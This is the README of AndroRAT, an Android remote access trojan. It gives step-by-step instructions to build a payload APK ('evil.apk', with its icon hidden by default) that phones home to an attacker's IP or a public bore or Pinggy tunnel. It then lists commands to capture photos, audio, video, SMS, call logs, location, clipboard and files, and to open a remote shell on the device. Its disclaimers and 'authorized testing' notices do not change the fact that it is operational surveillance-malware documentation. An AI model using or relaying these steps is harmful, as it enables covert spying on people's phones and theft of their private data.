**Disclaimer** : This software is meant for educational purposes only. I'm not responsible for any malicious use of the app.
# AndroRAT 

[![MIT License](https://img.shields.io/badge/license-MIT-blue.svg)](https://opensource.org/licenses/MIT) 
[![Twitter Follow](https://img.shields.io/twitter/follow/karma9874?label=Follow&style=social)](https://twitter.com/karma9874)
[![GitHub followers](https://img.shields.io/github/followers/karma9874?label=Follow&style=social)](https://github.com/karma9874)

AndroRAT is a tool designed to give the control of the android system remotely and retrieve informations from it. Androrat is a client/server application developed in Java Android for the client side and the Server is in Python. The server ships with a live **web console** (terminal feed, command runner, event logs, error tracker, media dump gallery).

> 📘 **New here?** Follow **[SETUP.md](SETUP.md)** — the complete step-by-step
> guide for new users: prerequisites, APK build, local + internet sessions,
> web console, command reference, verification checklist and troubleshooting.

> ### ⚠ Security notice — read this first
> The command channel is **plaintext and unauthenticated**: SMS, call logs,
> location, files, shell traffic and commands are readable and modifiable by
> anyone on the network path, and the Python listener accepts **any** client
> that connects. There is no TLS and no login. Run it only on networks and
> against devices you own and are explicitly authorized to test. A tunnel
> (see [Tunnels](#tunnels)) encrypts nothing end-to-end either — the tunnel
> operator can read the traffic. A real fix needs an authenticated, encrypted
> transport; that migration is on the roadmap below.

## Android support matrix

| Android | Status |
|---|---|
| 4.x (API 16–19) | No longer installable — `minSdkVersion` is now 21 |
| 5.0 – 5.1 (API 21–22) | Works as originally designed (install-time permissions) |
| 6.0 – 9.0 (API 23–28) | Works; permission prompts appear at first launch (runtime permissions) |
| 10 – 13 (API 29–33) | Works with OS-level limits (below) |
| 14 – 16+ (API 34+) | `targetSdkVersion 33` clears the Android 14 install floor and the stock "older version of Android" warning; explicit `exported` flags and `READ_MEDIA_*` grants are in place; same OS-level limits |

OS-level limits on modern devices (not fixable in app code):

* **IMEI/MEID** are hidden from non-privileged apps since Android 10 — `getSimDetails` reports `unavailable`.
* **Clipboard** reads from the background return empty on Android 10+ (unless the app is in focus).
* **Secret dialer code** `*#*#1337#*#*` (control panel) is blocked for non-system apps on Android 8+.
* **Audio recording** requires Android 8.0+ (API 26) — older devices get a clear message instead.
* **Video recording** needs the "display over other apps" grant on Android 7+ (the 1×1 preview surface).
* **OEM battery managers** (Xiaomi, Huawei, Oppo, ...) may still kill the background service despite the legacy target SDK; boot persistence is unreliable on modern devices.

## Prerequisites

* Python **3.6+** (tested on 3.11) — no pip dependencies
* Java **8** for the apktool build path (or Android Studio for building from `Android_Code/`)
* Optional, for internet mode: the [`bore`](https://github.com/ekzhang/bore) binary or any stock `ssh` client (see [Tunnels](#tunnels))

## Installation
```
git clone https://github.com/singhbhatiaryan/AndroRAT.git
cd AndroRAT
```
> This repository (`singhbhatiaryan/AndroRAT`) is the maintained, updated fork —
> clone **this** one, not the old upstream.

There is nothing to `pip install` — the server is stdlib-only now.

#### Note: 
While cloning the repository using Git bash on Windows, you may get the following error:
> error: unable to create file \<filename>: Filename too long

This is because the Git has a limit of 4096 characters for a filename, except on Windows when Git is compiled with msys. It uses an older version of the Windows API and there's a limit of 260 characters for a filename. 

You can circumvent this by setting `core.longpaths` to `true`.

> git config --system core.longpaths true

You must run Git bash with administrator privileges. 

## Tunnels

ngrok support has been removed (`--ngrok` now prints a migration notice).
The APK connects to a **bare TCP socket**, so a tunnel replacement must hand
out a plain `host:port` endpoint. Two free options qualify:

| Provider | Command | Public endpoint | Setup | Caveats |
|---|---|---|---|---|
| **bore** (default) | `--tunnel bore` | `bore.pub:<port>` | `cargo install bore-cli` or a [release binary](https://github.com/ekzhang/bore/releases) | random port per session — pin it with `--tunnel-port` |
| **Pinggy** | `--tunnel pinggy` | `<random>.a.free.pinggy.online:<port>` | nothing (uses stock `ssh`) | 60-minute cap per tunnel; port changes each restart |

```bash
# bore, with a pinned public port so the APK keeps working across restarts
python androRAT.py --build --tunnel bore --tunnel-port 41235 -o evil.apk
# Pinggy over ssh (zero install; tunnel dies after 60 min on the free tier)
python androRAT.py --build --tunnel pinggy -o evil.apk
```

**Build once, run forever:** add `--publish` and the app follows endpoint
changes automatically (it re-reads `tunnel_config.txt` in this repo on every
connect). First run `--build --tunnel ... --publish -o evil.apk`; later sessions
just run `--shell --tunnel ... --publish` — no rebuild, no reinstall. See
SETUP.md §5.4.

### Why not zrok or Cloudflare free tier?

Both were evaluated; **neither can replace ngrok for a bare-socket TCP client**:

* **zrok** — public shares are HTTP/HTTPS only. Raw TCP (`tcpTunnel`) is a
  *private*-share mode: the dialing side must run `zrok access private`,
  which the APK cannot do ([docs](https://netfoundry.io/docs/zrok/concepts/public-shares/)).
* **Cloudflare** — quick tunnels (TryCloudflare) are HTTP/HTTPS only; raw TCP
  is explicitly unsupported. Named tunnels can carry TCP, but the dialing
  side must run `cloudflared access tcp` and pass a Cloudflare Access login
  ([docs](https://developers.cloudflare.com/cloudflare-one/access-controls/applications/non-http/)).

Both become usable the day the transport moves to HTTPS/WebSocket instead of
raw TCP — which would also fix the plaintext-channel problem above (free TLS
from the tunnel). That migration is the top roadmap item.

## Usage (Windows and Linux)

> **Windows note:** the examples below say `python` — that is the command that
> works in PowerShell/cmd. `python3` on Windows is the Microsoft Store stub and
> prints "Python was not found". On some Linux/macOS systems the command is
> `python3` instead.

* To get the control panel of the app dial `*#*#1337#*#*` (For now it has only two options `Restart Activity` and `Uninstall`)
> Note: In order to use this feature in some devices you need to enable the option `display pop-up windows running in background` from the settings.

### Available Modes
* `--build` - for building the android apk 
* `--shell` - getting an interactive shell of the device
* `--tunnel [bore|pinggy]` - expose the listener over a free public TCP tunnel
* `--tunnel-port` - pin the public tunnel port (bore only)

### `build` mode

The apktool path builds from `Compiled_apk/` — a legacy decompiled-APK smali
snapshot kept in manual sync with the fixed sources in `Android_Code/` (see
the TODO below for regenerating it wholesale).

```
Usage:
  python androRAT.py --build --tunnel [bore|pinggy] [flags]
  Flags:
    -p, --port              LOCAL port to forward (optional, default 8000)
    -o, --output            Name for the apk file (optional, default "karma.apk")
    --tunnel-port           Pin the PUBLIC tunnel port (bore only)
    -icon, --icon           Visible icon after installing apk (by default set to hidden)
```

```
Usage:
  python androRAT.py --build [flags]
  Flags:
    -i, --ip                Attacker IP or hostname (required)
    -p, --port              Attacker port number (required, 1-65535)
    -o, --output            Name for the apk file (optional)
    -icon, --icon           Visible icon after installing apk (by default set to hidden)
```

Or you can manually build the apk by importing [Android Code](Android_Code) folder to Android Studio and changing the IP address and port number in [config.java](Android_Code/app/src/main/java/com/example/reverseshell2/config.java) file and then you can generate the signed apk from `Android Studio -> Build -> Generate Signed APK(s)`

> **How the apktool build configures the APK:** `build()` patches the IP,
> port and icon flag into `Compiled_apk/.../config.smali` from the same
> validated CLI values (port range and host format are checked first), runs
> apktool + signer with argument lists (never through a shell), and then
> **restores the original smali file** — the tracked tree no longer gets
> dirty and a smali layout change can no longer silently corrupt the config
> (the patch validates its own result and aborts otherwise). `config.java`
> and the smali snapshot now share the same defaults (`127.0.0.1:8080`).

> **Protocol note:** the Java sources in `Android_Code/` speak the framed
> protocol v2 (length-prefixed frames, no in-band sentinels, synchronized
> writers). The Python server auto-detects and also accepts the old
> sentinel protocol used by the prebuilt smali snapshot in `Compiled_apk/`.
> The snapshot predates the bug fixes in `Android_Code/` — building from
> source (Android Studio, or the CI artifact) gets the fixed, v2 client.

### `shell` mode
```
Usage:
  python androRAT.py --shell [flags]
  Flags:
    -i, --ip                Listener IP address (0.0.0.0 to accept from anywhere)
    -p, --port              Listener port number
    --web-port              Web console port (default 8787; 0 disables)
    --web-host              Web console bind address (default 127.0.0.1)
    --web-token             Require this token for the web console
```
After running the `shell` mode you will get an interpreter of the device. When
a session closes the listener keeps running — the device reconnects on its own.

## Web console

Every server run also starts a **web console** (default `http://127.0.0.1:8787`)
— a live control & telemetry dashboard for the same session the CLI drives:

* **Overview** — session state, device info, counters with sparklines, one-click command cards
* **Terminal** — the live interpreter feed plus a command bar (CLI and console share one command bus, so either can drive the device)
* **Logs** — every session event with level filters, search, export, clear
* **Errors** — grouped issue tracker: message, count, first/last seen, source
* **Dumps** — gallery of captured images, audio, video and text with previews and downloads

The console binds to `127.0.0.1` by default. If you expose it (e.g. `--web-host 0.0.0.0`),
**always** set `--web-token <secret>` — the token is passed as `?token=<secret>`
or `Authorization: Bearer <secret>`. Live updates use Server-Sent Events; all
log events are also persisted under `logs/session-*.log`.

Commands which can run on the interpreter
```
    deviceInfo                 --> returns basic info of the device
    camList                    --> returns cameraID  
    takepic [cameraID]         --> Takes picture from camera
    startVideo [cameraID]      --> starts recording the video
    stopVideo                  --> stop recording the video and return the video file
    startAudio                 --> starts recording the audio
    stopAudio                  --> stop recording the audio
    getSMS [inbox|sent]        --> returns inbox sms or sent sms in a file 
    getCallLogs                --> returns call logs in a file
    shell                      --> starts a sh shell of the device
    vibrate [number_of_times]  --> vibrate the device number of time
    getLocation                --> return the current location of the device
    getIP                      --> returns the ip of the device
    getSimDetails              --> returns the details of all sim of the device
    clear                      --> clears the screen
    getClipData                --> return the current saved text from the clipboard
    getMACAddress              --> returns the mac address of the device
    screenshot                 --> captures the screen (see note below)
    exit                       --> close the session (device will reconnect)
```
In the sh shell there are some sub commands
```
    get [full_file_path]        --> downloads the file to the local machine (file size upto 16 MB)
    put [filename]              --> uploads the file to the android device (/sdcard/temp/)
```
Dumps land in `Dumps/` (audio as `.m4a`, video as `.mp4`, pictures as `.jpg`,
screenshots as `.png`).

> **Screenshot note:** non-root screen capture uses Android's MediaProjection
> API, which **always shows a system consent dialog on the device** (and a
> capture indicator on Android 10+). Silent screen capture is not possible for
> third-party apps on stock Android — if the prompt is declined or the device
> runs Android < 5, the command returns an empty result and the console logs
> the failure.

## Using it over the internet (mobile data / any WiFi, not just your LAN)

The architecture is always: **phone dials OUT → tunnel endpoint → your machine**.
No inbound ports are needed on either side, so it works from mobile data, a
friend's WiFi, or anywhere else.

1. Install a tunnel provider (see above) — for a stable endpoint use **bore**
   with a pinned port:
   ```bash
   cargo install bore-cli      # or grab a release binary from GitHub
   ```
2. Build the APK through the tunnel. This starts the tunnel, pins its public
   port, **bakes the endpoint into the APK**, and starts the listener + web
   console on your machine:
   ```bash
   python androRAT.py --build --tunnel bore --tunnel-port 41235 -o evil.apk
   ```
   Output ends with something like:
   ```
   [INFO] Tunnel [bore] endpoint: bore.pub:41235  ->  127.0.0.1:8000
   [INFO] Web console at http://127.0.0.1:8787
   ```
3. Install `evil.apk` on the phone and open it once (grant the permission
   prompts). The phone connects **outbound** to `bore.pub:41235` — over mobile
   data or any WiFi — and the tunnel carries the session back to your listener.
4. Operate from the CLI interpreter or the web console. The listener keeps
   running after `exit`; the device reconnects on its own.
5. Restart behavior: with `--tunnel-port` pinned, the **same APK keeps working**
   after a reboot of your machine (as long as that port is still free on
   bore.pub). Without pinning, every tunnel restart gets a random port and the
   APK must be rebuilt.

**Alternatives:** `--tunnel pinggy` needs zero install (stock ssh) but the free
tier dies after 60 minutes and assigns a new port each run. Direct `-i <your
public IP> -p <port>` works if your ISP gives you a real public IP with port
forwarding.

**Understand the exposure:** the device channel is **plaintext and
unauthenticated** — the tunnel operator can read it, and anyone who finds the
public endpoint can connect as a "device". Pick an unguessable pinned port
(e.g. `--tunnel-port 41235` not 8080), keep the web console on 127.0.0.1 with
`--web-token`, and use this only against devices you own and are authorized to
test.

## Examples

* To build the apk using a public tunnel which will also set the listener:
```python androRAT.py --build --tunnel bore -o evil.apk```

* To build the apk using desired ip and port:
```python androRAT.py --build -i 192.168.x.x -p 8000 -o evil.apk```

* To get the interpreter:
```python androRAT.py --shell -i 0.0.0.0 -p 8000```

## Tests and CI

* `python -m pytest tests/` — 37 tests covering the protocol session layer, the web console and the logger
  (framing, split/merged messages, disconnects), the smali config patcher,
  input validation, and file-transfer parsing.
* GitHub Actions runs the Python tests and builds the Android app
  (`./gradlew assembleDebug testDebugUnitTest` from `Android_Code/`) on every
  push, and uploads the debug APK as a workflow artifact.

## Interpreter Examples
* Generating APK
<p align="center">
  <img src="Screenshots/6.JPG" width="800"/>
</p>
------------------------------------------------------------------------------------------------------------------------------  

* Some interpreter Commands 
<p align="center">
  <img src="Screenshots/1.JPG" width="800"/>
</p>
------------------------------------------------------------------------------------------------------------------------------

## Bundled build binaries

The apktool build uses two prebuilt jars in `Jar_utils/`. Pinned checksums:

```
bdeb66211d1dc1c71f138003ce35f6d0cd19af6f8de7ffbdd5b118d02d825a52  Jar_utils/apktool.jar
47ae984df200afbae292d6f950e517afb445d3c902a1edc7717a82c513c5e772  Jar_utils/sign.jar
```

Generated build output (`Compiled_apk/build/`, `Android_Code/app/release/`,
`*.apk`, `*.aab`) is no longer tracked in git.

## Troubleshooting

* **"bore not found on PATH"** — install it (`cargo install bore-cli`) or use `--tunnel pinggy` (stock ssh).
* **Device won't connect** — check the endpoint printed at build time; a
  random tunnel port changes on restart (pin with `--tunnel-port`, or rebuild).
* **Permission dialog never appears / features return "unavailable"** — grant
  the permissions manually in system settings; Android 10+ hides IMEI and
  background clipboard from every app.
* **Video fails on Android 7+** — grant "display over other apps" to the app.
* **Java not installed or found** — the apktool path needs Java 8 on PATH.
* **Build corrupts config / fails at patching** — the patcher validates the
  smali layout and refuses to guess; rebuild `Compiled_apk` from source if the
  snapshot diverged.

## Supporters:
[![rayep](https://avatars.githubusercontent.com/u/40718616?v=4&s=60)](https://github.com/rayep)

## TODO
* ~~Ngrok support~~ (replaced with bore/pinggy tunnels)
* ~~Screenshot command~~ (MediaProjection, consent-gated)
* Move the transport to HTTPS/Websocket (enables zrok/Cloudflare free tiers and encrypts the channel)
* Authenticated sessions (pre-shared key handshake)
* Raise targetSdk towards 33+ (needs a full background-execution rework)
* Regenerate the `Compiled_apk` smali snapshot from the fixed sources (it is
  manually patched to match `Android_Code/`; on a dev machine run
  `./gradlew :app:assembleDebug`, then `java -jar Jar_utils/apktool.jar d app-debug.apk`
  and replace the `Compiled_apk` smali tree with the output)
* Set up multi client

## License
AndroRAT is licensed under MIT license take a look at the [LICENSE](LICENSE) for more information.
